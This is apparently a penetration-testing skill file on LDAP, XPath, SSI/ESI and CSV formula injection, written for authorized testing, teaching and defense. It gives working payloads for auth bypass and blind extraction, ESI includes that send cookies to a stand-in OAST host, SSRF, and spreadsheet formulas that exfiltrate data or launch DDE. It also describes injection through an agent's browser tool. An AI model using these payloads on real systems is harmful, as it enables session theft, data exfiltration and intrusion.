---
name: godmode-niche-injection
description: "Lower-volume injection classes for authorized web testing, each with detection probes, payloads and a safe proof: LDAP filter injection (auth bypass, wildcard and blind attribute extraction, Mattermost CVE-2025-4573), XPath injection (auth bypass, blind document extraction, XPath 1.0 vs 2.0 functions, smolagents CVE-2025-11844), SSI and Edge Side Include injection (esi:include OAST detection, $(HTTP_COOKIE) exposure, GoSecure per-engine capability matrix), and CSV/formula injection (DDE, HYPERLINK and IMPORTXML exfiltration, UnoPim CVE-2025-55745, bounty eligibility caveats). Load when input may reach an LDAP filter, an XPath query, an ESI/SSI-processing page, or a spreadsheet export. Do not use for SQL (godmode-sqli), NoSQL (godmode-nosql-injection), template injection (godmode-ssti) or email header injection (godmode-crlf-injection)."
version: "1.0.0"
last_verified: "2026-12-31"
category: web
surface: "Web application: directory lookups, XML queries, edge caches, data exports"
severity: medium
difficulty: intermediate
triggers:
  - "ldap injection"
  - "xpath injection"
  - "esi injection"
  - "edge side include"
  - "ssi injection"
  - "csv injection"
  - "formula injection"
  - "dde injection"
tags:
  - injection
  - ldap
  - xpath
  - esi
  - csv-injection
  - web
mitre:
  - T1190
cwe:
  - CWE-90
  - CWE-643
  - CWE-97
  - CWE-1236
owasp:
  - "A03:2021"
  - "A05:2025"
  - "WSTG-INPV-06"
  - "WSTG-INPV-08"
  - "WSTG-INPV-09"
capec:
  - CAPEC-136
  - CAPEC-83
tools:
  - burp-suite
  - interactsh
  - xcat
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-sqli
  - godmode-ssti
  - godmode-xxe
  - godmode-crlf-injection
  - godmode-web-cache-poisoning
  - godmode-saml
  - godmode-business-logic
authorization: required
sources:
  - title: "CVE-2025-4573 — Mattermost LDAP group ID filter injection"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2025-4573"
    date: "2025-06-11"
    kind: cve
  - title: "CVE-2025-11844 — Hugging Face smolagents XPath injection in search_item_ctrl_f"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2025-11844"
    date: "2025-10-22"
    kind: cve
  - title: "CVE-2025-55745 — UnoPim Quick Export CSV injection"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2025-55745"
    date: "2025-08-22"
    kind: cve
  - title: "GoSecure (Louis Dion-Marcil) — Beyond XSS: Edge Side Include Injection"
    url: "https://www.gosecure.net/blog/2018/04/03/beyond-xss-edge-side-include-injection/"
    date: "2018-04-03"
    kind: research
  - title: "Louis Dion-Marcil — Edge Side Include Injection: Abusing Caching Servers into SSRF and Transparent Session Hijacking (Black Hat USA / DEF CON 26)"
    url: "https://infocondb.org/con/def-con/def-con-26/edge-side-include-injection-abusing-caching-servers-into-ssrf-and-transparent-session-hijacking"
    date: "2018-08"
    kind: talk
  - title: "PayloadsAllTheThings — LDAP Injection"
    url: "https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/LDAP%20Injection"
    kind: research
  - title: "PayloadsAllTheThings — XPATH Injection"
    url: "https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XPATH%20Injection"
    kind: research
  - title: "PayloadsAllTheThings — Server Side Include Injection (incl. ESI capability table)"
    url: "https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Include%20Injection"
    kind: research
  - title: "OWASP Community — CSV Injection"
    url: "https://owasp.org/www-community/attacks/CSV_Injection"
    kind: standard
  - title: "HackerOne — Core Ineligible Findings"
    url: "https://docs.hackerone.com/en/articles/8494488-core-ineligible-findings"
    date: "2025-05-19"
    kind: docs
  - title: "Google Bug Hunters — CSV formula injection (invalid reports)"
    url: "https://bughunters.google.com/learn/invalid-reports/google-products/4965108570390528/csv-formula-injection"
    kind: docs
  - title: "Microsoft — Manage DDE and OLE activation security settings in Excel (KB5010321)"
    url: "https://support.microsoft.com/help/5010321"
    kind: docs
  - title: "Bugcrowd Vulnerability Rating Taxonomy (release 2026-07-08)"
    url: "https://github.com/bugcrowd/vulnerability-rating-taxonomy"
    date: "2026-07-08"
    kind: standard
  - title: "xcat — XPath injection automation"
    url: "https://github.com/orf/xcat"
    kind: tool
---

# Niche Injection — LDAP, XPath, SSI/ESI, CSV

These classes show up less often than SQLi or XSS, which is exactly why they survive in enterprise portals, SSO glue code, edge caches and export features. Each section gives the sink, a low-noise probe, the payloads that matter, and the proof a triager will accept. Email header and SMTP injection live in `godmode-crlf-injection`; XSLT belongs to `godmode-xxe`; XPath inside SAML signature checks belongs to `godmode-saml`.

> **Authorization:** Only test within a written, authorized scope. LDAP and XPath extraction read directory and document data: target your own test account's attributes. ESI includes trigger server-side requests: point them only at your own OAST host. CSV payloads run on whoever opens the export: use non-executing formulas (`=1+1`) and your own spreadsheet. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Spot the sink** from features: directory search, "login with corporate account", people pickers (LDAP); XML-backed config or catalog search (XPath); CDN/edge caching with fragment assembly (ESI) or `.shtml` pages (SSI); "Export to CSV/Excel" (formula).
2. **Probe** with the class-specific breaker below and compare against a baseline.
3. **Confirm** with a true/false pair or an OAST callback.
4. **Escalate** only as far as needed: auth bypass, one attribute prefix, one cookie name, one formula.
5. **Report** with the class-specific impact argument (eligibility differs a lot between classes).

---

## Reconnaissance & Surface Mapping

| Class | Clues |
|---|---|
| LDAP | login forms that accept `DOMAIN\user`, people search returning `cn`/`mail`/`ou`, errors mentioning `javax.naming`, `LDAPException`, `Bad search filter`, `ldap_search` |
| XPath | XML responses, `.xml` data files, Java/.NET/PHP apps using `XPathExpression`, `SelectNodes`, `DOMXPath`, errors `XPathException`, `Invalid predicate`; agent/browser tools querying DOM with XPath |
| SSI | `.shtml`/`.stm` pages, Apache `mod_include`, nginx `ssi on` |
| ESI | `Surrogate-Control: content="ESI/1.0"` or `Surrogate-Capability` headers, Akamai/Fastly/Varnish/Squid/Apache Traffic Server/Oracle Web Cache in front; cached pages assembled from fragments |
| CSV | export buttons, report schedulers, admin downloads of user-supplied fields (names, comments, addresses) |

---

## LDAP Injection

### Detection

```text
*                      # wildcard: more results / login as first user?
*)                     # unbalanced paren -> error vs baseline
admin*                 # prefix match
\2a                    # escaped '*' should be literal; if it still matches, escaping is broken
```

A filter like `(&(uid=INPUT)(userPassword=INPUT2))` is the classic login shape. A search error on `)` with a normal response on `\29` means input reaches the filter unescaped.

### Exploitation

```text
user=*)(uid=*))(|(uid=*     pass=anything      # always-true OR branch
user=admin)(!(&(1=0         pass=q))           # neutralizes the password clause
user=admin)(|(uid=*                            # OR in an attribute you control
user=*)(mail=*@internal.example                # attribute existence / enumeration
```

Blind extraction walks an attribute with wildcards: `(&(uid=tester1)(description=a*))`, `ab*`, ... and uses the result difference as the oracle. Attribute discovery uses `*)(ATTRIBUTE=*` with a wordlist (`mail`, `cn`, `sn`, `givenName`, `telephoneNumber`, `description`, custom `x-*` attributes).

Notes:

- Active Directory never returns `unicodePwd` and does not allow substring matching on it; target other sensitive attributes (`description`, `info`, custom token attributes) or auth logic instead.
- OpenLDAP `userPassword` is an octet string; substring filters often do not apply, but ordering match (`userPassword:2.5.13.18:=\xx`) has been used for byte-wise comparison where ACLs allow comparisons.
- **CVE-2025-4573 (Mattermost):** an administrator with the group-management permission could inject into an LDAP search filter through `PUT /api/v4/ldap/groups/{remote_id}/link` when `objectGUID` is the group ID attribute (10.7.x ≤ 10.7.1, 10.6.x ≤ 10.6.3, 10.5.x ≤ 10.5.4, 9.11.x ≤ 9.11.13). It shows the sink is often an identifier path parameter, not a search box.

---

## XPath Injection

### Detection

```text
'                         # syntax error vs baseline
' or '1'='1               # true
' and '1'='2              # false
x' or name()='username' or 'x'='y
```

### Exploitation

```text
' or '1'='1                                   # login bypass in user/password predicates
' or ''='
') or ('1'='1
' and count(/*)=1 and '1'='1                  # structure probing
' and string-length(name(/*[1]))=5 and '1'='1
' and substring(name(/*[1]),1,1)='u' and '1'='1
') and starts-with(../password,'c             # walk a sibling node
')] | //user/*[contains(*,'                   # union-style when output is reflected
```

Blind extraction uses `string-length()` then `substring()` per character. `codepoints-to-string()`, `doc()` and `lower-case()` exist only in XPath 2.0+/XQuery; XPath 1.0 engines (most Java `javax.xml.xpath`, .NET `XPathNavigator`, PHP `DOMXPath`, libxml2) reject them, which is itself a fingerprint. `doc('//attacker/share')` style out-of-band reads need a 2.0 engine and network access. Automate with `xcat` once a boolean oracle is confirmed.

**CVE-2025-11844 (smolagents):** `search_item_ctrl_f` in `vision_web_browser.py` concatenated input into an XPath expression (fixed in 1.22.0). In agent tooling, the "user input" can be a page or a prompt the agent reads: prove it by making the tool select an element it should not, not by attacking the host.

---

## SSI and ESI Injection

### SSI (origin server)

```text
<!--#echo var="DATE_LOCAL" -->       # safe detection: server date appears
<!--#echo var="DOCUMENT_NAME" -->
<!--#include virtual="/index.html" -->
```

If `DATE_LOCAL` renders, SSI is evaluated. `<!--#exec cmd=... -->` is remote code execution; do not send it without explicit approval, and then only `id` (see `godmode-rce`).

### ESI (edge/surrogate)

Surrogates cannot tell ESI tags from the origin apart from tags injected into the origin's response, so reflected input becomes edge-side markup. Detection:

```html
FOO<!--esi-->BAR                                      <!-- renders FOOBAR when ESI is parsed -->
<esi:include src="https://<id>.oast.example/esi"/>   <!-- blind: watch for the surrogate's callback -->
```

Impacts once confirmed (capability depends on the engine):

```html
<esi:include src="https://<id>.oast.example/?c=$(HTTP_COOKIE)"/>     <!-- cookies incl. HttpOnly -->
<esi:vars>$(HTTP_COOKIE{PHPSESSID})</esi:vars>                         <!-- one named cookie -->
<esi:vars>$(HTTP_HEADER{Cookie})</esi:vars>                            <!-- ATS cookie allow-list bypass -->
<esi:include src="http://internal-host/server-status"/>               <!-- SSRF via the surrogate -->
```

Capability matrix reported by GoSecure (2018, reproduced in PayloadsAllTheThings):

| Engine | Includes | Vars | Cookies | Upstream headers required | Host allow-list |
|---|---|---|---|---|---|
| Squid3 | Yes | Yes | Yes | Yes | No |
| Varnish Cache | Yes | No | No | Yes | Yes |
| Fastly | Yes | No | No | No | Yes |
| Akamai ESI Test Server | Yes | Yes | Yes | No | No |
| NodeJS `esi` | Yes | Yes | Yes | No | No |
| NodeJS `nodesi` | Yes | No | No | No | Optional |

The talk also demonstrated Apache Traffic Server SSRF and Oracle Web Cache cookie leakage. Re-test engine behavior on the target; vendors have changed defaults since 2018. ESI includes on a cached page can affect every visitor: use a unique cache-buster and coordinate with `godmode-web-cache-poisoning`.

---

## CSV / Formula Injection

### Detection and payloads

Put a harmless formula in a field that ends up in an export, export, open in a spreadsheet you control:

```text
=1+1
+1+1
-1+1
@SUM(1+1)
=HYPERLINK("https://<id>.oast.example/?d="&A2,"Click for details")
```

Google Sheets fetch functions (for example `=IMPORTXML(CONCAT("https://<id>.oast.example/?v=",A2),"//a")`) can send cell data to a URL when the sheet is opened and external data is allowed. Excel DDE payloads (`=cmd|' /C calc'!A0` style) depend on DDE server launch, which Microsoft documents as disabled by default in current Excel (KB5010321); expect them to fail or prompt.

Bypass the naive "starts with `=`" filter: leading `+`, `-`, `@`, tab (`0x09`), CR (`0x0D`), LF (`0x0A`), full-width `＝` `＋` `－` `＠` (some locales), or a field separator and quote that start a new cell mid-value (`foo",=1+1,"`). OWASP lists these.

### Eligibility and impact

- HackerOne's Core Ineligible Findings list CSV injection as theoretical without demonstrated impact; Google Bug Hunters lists it under invalid reports for its products. Bugcrowd's VRT (2026-07-08) rates External Behavior > CSV Injection as P5.
- It becomes reportable when a lower-privileged user's input lands in an export a higher-privileged user opens and a realistic payload causes harm (data exfiltration via fetch functions, phishing hyperlink with the victim's data), or when a CVE-class product flaw exists, like **UnoPim < 0.3.1 Quick Export (CVE-2025-55745)**.

---

## Current Techniques & Recent CVEs

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2025-10 | CVE-2025-11844 XPath injection in an agent browser tool | smolagents < 1.22.0 | CVE record (CWE-643) |
| 2025-08 | CVE-2025-55745 CSV injection in Quick Export | UnoPim < 0.3.1 | CVE record (CWE-1236) |
| 2025-06 | CVE-2025-4573 LDAP filter injection via group ID path parameter | Mattermost 10.7.x ≤ 10.7.1, 10.6.x ≤ 10.6.3, 10.5.x ≤ 10.5.4, 9.11.x ≤ 9.11.13 | CVE record (CWE-90); admin permission required |
| 2025-05 | CSV injection listed as core ineligible without impact | HackerOne programs | HackerOne docs |
| 2018 | ESI injection: cookie theft, SSRF, cache abuse across surrogates | Squid, Varnish, Fastly, Akamai, ATS, Oracle Web Cache, Node ESI | GoSecure / Black Hat USA and DEF CON 26 |

---

## WAF / Filter / Defense Bypass

- **LDAP:** hex escapes the app decodes before building the filter (`\2a` for `*`, `\28`/`\29` for parentheses), NUL truncation of the remaining filter in C-based stacks (`admin)%00`), and attributes the WAF does not list.
- **XPath:** `or`/`and` alternatives with `|` unions, `normalize-space()`, numeric predicates (`' or 1=1 or 'a'='b`), and double-quote contexts (`" or "1"="1`).
- **ESI:** split the tag across reflected parameters, use `<!--esi ... -->` comment forms, and HTML-entity or case variants where the surrogate parser is lenient; filters that escape `<` before the surrogate sees it stop ESI entirely.
- **CSV:** the leading-character list above, separators and quotes, and formulas in fields that are concatenated (`first + " " + last`).

More payloads per class: [arsenal](arsenal.md).

---

## Proving Impact (Safe PoC)

- **LDAP:** log in as your own test account with a wildcard password, or recover the first characters of a `description` value you set on your own entry.
- **XPath:** a true/false pair plus `string-length(name(/*[1]))` of the root element; extract a node you planted, not other users' data.
- **SSI:** `<!--#echo var="DATE_LOCAL" -->` rendering the server date.
- **ESI:** an OAST callback from the surrogate's IP with a unique id, and `$(HTTP_COOKIE{name})` of a test cookie you set yourself.
- **CSV:** a screenshot of `=1+1` rendering as `2` (or a `HYPERLINK` to your OAST host) in the exported file, plus the privilege path (who supplies the value, who opens the export).

---

## Detection / Defender View

- **LDAP:** directory server logs (OpenLDAP `stats` logging, AD diagnostic logging for LDAP interface events, event 1644 for expensive/inefficient searches) showing filters with `*)(`, `|(`, unbalanced parentheses, or a burst of incrementally longer substring filters from the app's bind account.
- **XPath:** application exceptions (`XPathExpressionException`, `XPathException`) correlated with quote characters in parameters; WAF rules for `' or '`, `count(/`, `string-length(name(`.
- **SSI/ESI:** `<!--#`, `<esi:`, `$(HTTP_COOKIE` in request parameters; surrogate access logs with includes to external hosts; outbound requests from edge nodes to unknown domains.
- **CSV:** export contents beginning with `=`, `+`, `-`, `@` or control characters; DLP or mail gateways flagging spreadsheet formulas that call external URLs.

## Remediation

- **LDAP:** escape filter metacharacters per RFC 4515 (`*`, `(`, `)`, `\`, NUL) with the platform's encoder (`LdapEncoder.filterEncode` in Spring, `ldap_escape($v, '', LDAP_ESCAPE_FILTER)` in PHP, `ldap3.utils.conv.escape_filter_chars` in Python); escape DNs separately; bind with a least-privilege account; upgrade Mattermost past the fixed releases.
- **XPath:** use parameterized XPath (variable resolvers, `XPathVariableResolver` in Java, `XsltArgumentList`/custom contexts in .NET) instead of string building; validate identifiers against an allow-list; upgrade smolagents to 1.22.0 or later.
- **SSI/ESI:** disable SSI where unused; enable ESI processing only for trusted upstream responses, HTML-encode user input before the surrogate sees it, restrict include hosts with an allow-list, and keep cookie access disabled in ESI configs.
- **CSV:** neutralize cells that start with `=`, `+`, `-`, `@`, tab, CR, LF or full-width variants, wrap fields in quotes, escape embedded quotes, and prepend a single quote; OWASP notes Excel can re-activate formulas after save and reopen and suggests a tab prefix inside the quoted field for Excel-bound exports. Upgrade UnoPim to 0.3.1 or later.

## Engagement Cheatsheet

```bash
# LDAP
curl -s -d 'user=*&pass=x' https://t/login -o /dev/null -w '%{http_code} %{size_download}\n'
curl -s -d 'user=tester1)(|(uid=*&pass=x' https://t/login -o /dev/null -w '%{http_code}\n'
# XPath
curl -s "https://t/search?q=x'%20or%20'1'='1" | wc -c ; curl -s "https://t/search?q=x'%20and%20'1'='2" | wc -c
# ESI (blind)
curl -s "https://t/page?name=%3Cesi:include%20src=%22https://ID.oast.example/esi%22/%3E&cb=$RANDOM" -o /dev/null
curl -sI https://t/ | grep -i surrogate
# CSV
# set display name to =1+1 on your test account, export, open locally
```

## Pitfalls & OPSEC

- LDAP `*` login success may be a feature (wildcard search) rather than a bypass: prove the password clause was neutralized.
- XPath errors from XML parsing (malformed XML) are not XPath injection; confirm with a true/false pair.
- ESI may be enabled only on certain paths or content types; a negative on one page is not a negative for the host.
- Never send `<!--#exec` or DDE command payloads as a first probe; they are destructive in intent and often out of program rules.
- CSV findings without a privilege boundary are commonly closed as informative; build the impact story first.

## Key References

- CWE-90, CWE-643, CWE-97, CWE-1236; CAPEC-136 (LDAP Injection), CAPEC-83 (XPath Injection); OWASP A03:2021 / A05:2025; WSTG-INPV-06 (LDAP), WSTG-INPV-08 (SSI), WSTG-INPV-09 (XPath); ATT&CK T1190.
- NVD — CVE-2025-4573 https://nvd.nist.gov/vuln/detail/CVE-2025-4573 ; CVE-2025-11844 https://nvd.nist.gov/vuln/detail/CVE-2025-11844 ; CVE-2025-55745 https://nvd.nist.gov/vuln/detail/CVE-2025-55745
- GoSecure — Beyond XSS: Edge Side Include Injection (2018-04-03) — https://www.gosecure.net/blog/2018/04/03/beyond-xss-edge-side-include-injection/ ; DEF CON 26 talk — https://infocondb.org/con/def-con/def-con-26/edge-side-include-injection-abusing-caching-servers-into-ssrf-and-transparent-session-hijacking
- PayloadsAllTheThings — LDAP, XPATH and Server Side Include Injection — https://github.com/swisskyrepo/PayloadsAllTheThings
- OWASP — CSV Injection — https://owasp.org/www-community/attacks/CSV_Injection ; Microsoft KB5010321 — https://support.microsoft.com/help/5010321
- HackerOne Core Ineligible Findings — https://docs.hackerone.com/en/articles/8494488-core-ineligible-findings ; Google Bug Hunters CSV formula injection — https://bughunters.google.com/learn/invalid-reports/google-products/4965108570390528/csv-formula-injection
- Bugcrowd VRT — https://github.com/bugcrowd/vulnerability-rating-taxonomy ; xcat — https://github.com/orf/xcat
